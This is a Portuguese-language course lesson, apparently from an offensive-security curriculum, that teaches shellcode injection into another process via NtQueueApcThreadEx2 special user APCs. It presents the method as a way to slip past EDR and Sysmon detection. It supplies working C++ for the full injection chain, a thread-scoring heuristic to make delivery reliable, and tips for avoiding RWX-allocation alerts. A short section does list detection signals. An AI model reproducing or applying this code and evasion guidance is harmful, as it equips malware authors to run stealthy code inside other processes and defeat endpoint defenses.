# 📘 5.8 — NtQueueApcThreadEx2: Injeção de APC de Usuário Especial — Nível Iniciante

> **Objetivo:** Entender o que é a injeção de APC, por que ela é mais furtiva que o `CreateRemoteThread`, o que é o "APC de usuário especial" (`NtQueueApcThreadEx2`), como funciona a seleção de threads (`FindBestApcThread`), e como codar o fluxo de injeção. Escrito para quem nunca ouviu falar de APC, de thread ou de `NtQueueApcThreadEx2`.

---

## 🧩 1. O Conceito (com suas palavras)

A **injeção de processo clássica** (`CreateRemoteThread`) cria uma **nova thread** no processo alvo. A criação de threads é um dos eventos **mais monitorados** na telemetria EDR — o Sysmon EID 8, o provedor de processos ETW e a maioria dos conjuntos de regras comportamentais procuram especificamente pela **criação de threads entre processos**.

A **injeção de APC (Asynchronous Procedure Call)** enfileira uma **chamada de função** em uma **thread existente**. **Nenhuma nova thread é criada.** O shellcode do atacante é executado dentro de uma thread que **já estava presente** no processo alvo, fazendo com que a execução pareça uma **continuação normal** da atividade dessa thread.

**Por que isso importa?**
Porque, ao **não criar uma nova thread**, você **burla** o Sysmon EID 8 e a maioria das regras que detectam `CreateRemoteThread`. O APC é executado **dentro** de uma thread legítima, o que é muito mais furtivo.

**Analogia:** A injeção clássica é como **contratar um funcionário novo** (todo mundo vê a contratação). A injeção de APC é como **entregar uma tarefa para um funcionário que já está lá** (ninguém vê a contratação).

---

## 🧠 2. A Lógica: APC Regular vs. APC de Usuário Especial (Passo a Passo)

### 2.1 APC Regular (`NtQueueApcThread`) — A Limitação

Uma **APC regular** em modo de usuário só é entregue quando a thread de destino **entra em uma espera alertável** — uma chamada bloqueante que aceita explicitamente APCs:

- `SleepEx(timeout, TRUE)`
- `WaitForSingleObjectEx(handle, timeout, TRUE)`
- `WaitForMultipleObjectsEx(n, handles, wait, timeout, TRUE)`
- `MsgWaitForMultipleObjectsEx(..., MWMO_ALERTABLE)`

**Se a thread nunca entrar em um estado de espera alertável**, a APC é enfileirada e **permanece lá indefinidamente**. Ela **nunca é executada**. Este é o **problema fundamental** da injeção de APC clássica: o atacante precisa **adivinhar** que a thread alvo eventualmente chamará uma dessas funções.

### 2.2 APC de Usuário Especial (`NtQueueApcThreadEx2`) — A Solução

`NtQueueApcThreadEx2` é uma **extensão não documentada** de `NtQueueApcThread`, disponível desde o **Windows 10 20H1**. Quando chamada com o sinalizador **`QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC`** (valor: `1`), ela enfileira uma **APC de usuário especial** que **não exige** que a thread esteja em um estado de alerta.

**Um APC de usuário especial é disparado na próxima transição do modo kernel para o modo usuário da thread de destino.** Sempre que a thread **retorna de uma chamada de sistema** (qualquer syscall) ou sai de uma espera do kernel que retorna ao modo usuário, o APC é disparado **primeiro**.

**Isso aumenta drasticamente a janela de entrega.** A maioria das threads em processos ativos faz **chamadas de sistema continuamente** — E/S de arquivos, operações com handles, verificações de filas de mensagens, callbacks de temporizadores. O APC será acionado na **próxima vez** que qualquer uma dessas chamadas de sistema for concluída.

### 2.3 A API `NtQueueApcThreadEx2`

```c
NTSTATUS NtQueueApcThreadEx2(
    HANDLE           ThreadHandle,    // thread alvo, precisa de THREAD_SET_CONTEXT
    HANDLE           ReserveHandle,   // sempre NULL para esta técnica
    ULONG            ApcFlags,        // QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC = 1
    PPS_APC_ROUTINE  ApcRoutine,      // ponteiro para o shellcode no processo alvo
    PVOID            ApcArgument1,    // primeiro arg passado à rotina (NULL para shellcode)
    PVOID            ApcArgument2,    // segundo arg (NULL)
    PVOID            ApcArgument3     // terceiro arg (NULL)
);
```

**A função não está declarada nos cabeçalhos padrão do SDK.** Ela precisa ser resolvida dinamicamente:

```c
auto fNtQueueApcThreadEx2 = (pNtQueueApcThreadEx2)GetProcAddress(
    GetModuleHandleA("ntdll"), "NtQueueApcThreadEx2");
```

**Permissões de handle de thread necessárias:** `THREAD_SET_CONTEXT` apenas.
**Permissões de handle de processo necessárias:** `PROCESS_VM_OPERATION | PROCESS_VM_WRITE` apenas.

### 2.4 O Fluxo de Injeção

| Etapa | API | Detalhe |
| :--- | :--- | :--- |
| 1 | Seleção de thread | Encontre a melhor thread para atacar (consulte a Seção 5). Direito mínimo: `THREAD_SET_CONTEXT`. |
| 2 | `OpenProcess(PROCESS_VM_OPERATION \| PROCESS_VM_WRITE, pid)` | Abre o processo alvo. |
| 3 | `VirtualAllocEx(hProc, NULL, len, MEM_COMMIT, PAGE_READWRITE)` | Aloca memória **RW** no destino. **NÃO** solicitar RWX aqui. |
| 4 | `WriteProcessMemory(hProc, mem, payload, len)` | Escreve o shellcode (descriptografado). |
| 5 | `VirtualProtectEx(hProc, mem, len, PAGE_EXECUTE_READ, &old)` | Altera para **RX**. A memória agora está protegida contra gravação e executável. **RW + WPM + VPE é menos detectável do que uma única alocação RWX.** |
| 6 | `NtQueueApcThreadEx2(hThread, NULL, 1, mem, NULL, NULL, NULL)` | Enfileira o APC especial. Retorna `STATUS_SUCCESS` imediatamente, **independentemente** de o APC ser executado ou não. |
| 7 | Transição do kernel para o usuário | Na próxima chamada de sistema (syscall) retornada na thread de destino, o Windows despacha o APC. O shellcode é executado no contexto da thread. |

**Nota sobre `VirtualAllocEx` + `PAGE_EXECUTE_READWRITE`:** alocar com RWX em uma única chamada é funcionalmente correto, mas produz um **alerta EDR de alta intensidade** — uma região RWX privada anônima é um dos indicadores mais fortes de preparação de shellcode. A sequência **RW → WPM → `VirtualProtectEx`(RX)** é preferível.

### 2.5 A Restrição Central — Seleção de Threads

`NtQueueApcThreadEx2` retorna `STATUS_SUCCESS` (`0`) **mesmo que a thread alvo nunca execute o APC**. Não há erro. Não há feedback. O atacante deve **garantir** que a thread selecionada realmente entregará o resultado.

**Linhas que entregam resultados confiáveis:**
- Threads de modo de usuário **ativas** e de **longa duração** com **alta contagem de ciclos acumulada**.
- **ThreadPool workers** (descrição: `"ThreadPool"`, `"Worker"`, vazio).
- Threads na faixa de **prioridade dinâmica normal** (8–10).
- Threads com **contagem de suspensão = 0**.

**Tópicos que falham frequentemente:**
- Threads em **esperas permanentes** do kernel que nunca retornam ao modo de usuário.
- Threads **suspensas** (contagem de suspensão > 0).
- Threads de **composição ou gráficos** especializados (`"DManip"`, `"Composition"`, `"VideoCapture"`, `"BrokerEvent"`, `"DMIT"`).
- Threads **completamente ociosas** (zero ciclos acumulados e zero tempo de CPU).

### 2.6 `FindBestApcThread` — A Heurística de Pontuação

Com base em testes empíricos em cinco processos reais (`mmc.exe`, `notepad.exe`, `msedge.exe`, `svchost.exe`, e `mmc.exe` com diferentes configurações de threads), foi desenvolvida uma **função de pontuação** para selecionar a thread mais confiável.

**Dados de thread coletados via `NtQueryInformationThread`:**

| Classe de informações | Campo | Usar |
| :--- | :--- | :--- |
| `ThreadTimes` | Tempo de CPU do usuário + kernel | Indicador de atividade. |
| `ThreadCycleTime` | Ciclos de CPU acumulados | Pontuação da atividade principal. |
| `ThreadBasicInformation` | Prioridade dinâmica | Bônus/penalidade de faixa de prioridade. |
| `ThreadSuspendCount` | Contagem de suspensão | Penalidade severa se > 0. |
| Descrição da thread | String | Correspondência de padrões. |

**Lógica de pontuação:**
```c
base score = cycles / 1,000,000 + cpuTime / 100,000

if suspendCount == 0:       score += 300
if priority in [8..10]:     score += 150
if description is good:     score += 200   // vazio, "ThreadPool", "Worker", "pool", "Foreground"

if suspendCount > 0:        score -= 150 * suspendCount
if description is bad:      score -= 100   // não vazio + não está na lista boa
if description is very bad: score -= 250   // "DManip", "Composition", "VideoCapture", "BrokerEvent", "DMIT"
if priority < 1 or > 15:    score -= 100

skip entirely: cycles == 0 AND cpuTime == 0
```

Todos os candidatos são classificados por pontuação em ordem decrescente, com a contagem de ciclos como critério de desempate. A thread com a pontuação **mais alta** é retornada como o alvo da injeção.

**Principais conclusões da pesquisa:**
- O sucesso ou o fracasso é determinado **quase inteiramente pela seleção da thread**, e não pela própria chamada da API.
- Threads ativas com atividade de CPU **diferente de zero** e contagem de suspensão **zero** forneceram APCs de forma confiável em todos os processos testados.
- Os fios com **alto número de ciclos acumulados** foram o **fator preditivo mais forte** para o sucesso da entrega.
- Threads de **propósito específico** (gráficos, compositor, agente de eventos) **falharam consistentemente** em entregar resultados, apesar da flag `SPECIAL_USER_APC`.
- A heurística de pontuação produziu resultados confiáveis nos processos testados, sem a necessidade de identificação manual da thread.

---

## 💻 3. O Código: NtQueueApcThreadEx2 (Linha por Linha)

Aqui está o código do curso, explicado linha por linha.

```cpp
// 1. Resolve a função NtQueueApcThreadEx2
HMODULE hNtdll = GetModuleHandleA("ntdll");
auto fNtQueueApcThreadEx2 = (pNtQueueApcThreadEx2)GetProcAddress(hNtdll, "NtQueueApcThreadEx2");

// 2. Abre o processo alvo
HANDLE hProcess = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE, FALSE, targetPid);

// 3. Aloca memória RW no destino
LPVOID pMem = VirtualAllocEx(hProcess, NULL, shellcodeSize, MEM_COMMIT, PAGE_READWRITE);

// 4. Escreve o shellcode
WriteProcessMemory(hProcess, pMem, shellcode, shellcodeSize, NULL);

// 5. Altera a proteção para RX
DWORD oldProtect;
VirtualProtectEx(hProcess, pMem, shellcodeSize, PAGE_EXECUTE_READ, &oldProtect);

// 6. Seleciona a melhor thread
HANDLE hThread = FindBestApcThread(targetPid);

// 7. Enfileira o APC especial
NTSTATUS status = fNtQueueApcThreadEx2(
    hThread,
    NULL,
    1,              // QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC
    (PPS_APC_ROUTINE)pMem,
    NULL, NULL, NULL
);

// 8. Fecha os handles
CloseHandle(hThread);
CloseHandle(hProcess);
```

**O que cada linha faz:**
- `GetProcAddress(..., "NtQueueApcThreadEx2")` → resolve a função em runtime (não está no SDK).
- `OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE, ...)` → abre o processo alvo com os direitos mínimos.
- `VirtualAllocEx(..., PAGE_READWRITE)` → aloca memória RW (não RWX).
- `WriteProcessMemory(...)` → escreve o shellcode.
- `VirtualProtectEx(..., PAGE_EXECUTE_READ, ...)` → altera para RX.
- `FindBestApcThread(targetPid)` → seleciona a melhor thread (via a heurística de pontuação).
- `fNtQueueApcThreadEx2(hThread, NULL, 1, pMem, NULL, NULL, NULL)` → enfileira o APC especial.
- `CloseHandle` → libera os handles.

---

## 🔬 4. O Teste (O Que Fazer para Provar que Entendeu)

1. **Compile** o código do curso (x64, Visual Studio, linkando `ntdll.lib`).
2. **Rode** o programa com um processo alvo (ex: `notepad.exe`).
3. **Verifique** se o shellcode executou (ex: se o shellcode abre a calculadora, a calculadora deve abrir).
4. **Verifique** se **não** houve `CreateRemoteThread` (o que é o ponto da técnica).
5. **Conclusão:** Se o shellcode executou **sem** `CreateRemoteThread`, você **entendeu** o `NtQueueApcThreadEx2`.

---

## ⚠️ 5. O Que Pode Dar Errado (e Como Corrigir)

- **O `NtQueueApcThreadEx2` retorna `STATUS_SUCCESS`, mas o shellcode não executa:** a thread selecionada **não entregou** o APC. Use `FindBestApcThread` para maximizar a probabilidade.
- **A thread está suspensa:** a contagem de suspensão > 0 impede a entrega. A heurística penaliza isso.
- **A thread está em uma espera permanente:** a thread nunca retorna ao modo usuário, então o APC nunca é despachado. A heurística penaliza threads ociosas.
- **O EDR vê:** `VirtualAllocEx` em outro processo (Sysmon EID 10, ETW). `WriteProcessMemory` (Sysmon EID 10, EDR comportamental). Região de memória **RWX** (anomalia EDR VAD, scanner de memória). `NtQueueApcThreadEx2` (API incomum; APC enfileirada na thread de outro processo; provedor ETW ntdll, monitor de API EDR). Padrão de shellcode em memória remota (bytes de stub conhecidos no processo remoto; scanner de memória). Entrega inesperada de APC (a thread executa código que não está em sua pilha de chamadas normal; evento de despacho do modo de usuário ETW). `OpenProcess(VM_OP | VM_WRITE)` (acesso de processo para escrita a partir de processo não relacionado).

---

## 📚 6. Para Ir Além (O Que Estudar Depois)

- **`FindBestApcThread`:** estude a heurística de pontuação em detalhes (o código completo está no repositório do curso).
- **Outras variantes de APC:** estude `NtQueueApcThread` (regular) e `NtQueueApcThreadEx`.
- **Process Injection Detection:** estude como os EDRs detectam a injeção de APC (via `VirtualAllocEx`, `WriteProcessMemory`, `NtQueueApcThreadEx2`).
- **Early Bird APC Injection:** estude a técnica que enfileira o APC em um processo **recém-criado** (antes de ele executar).
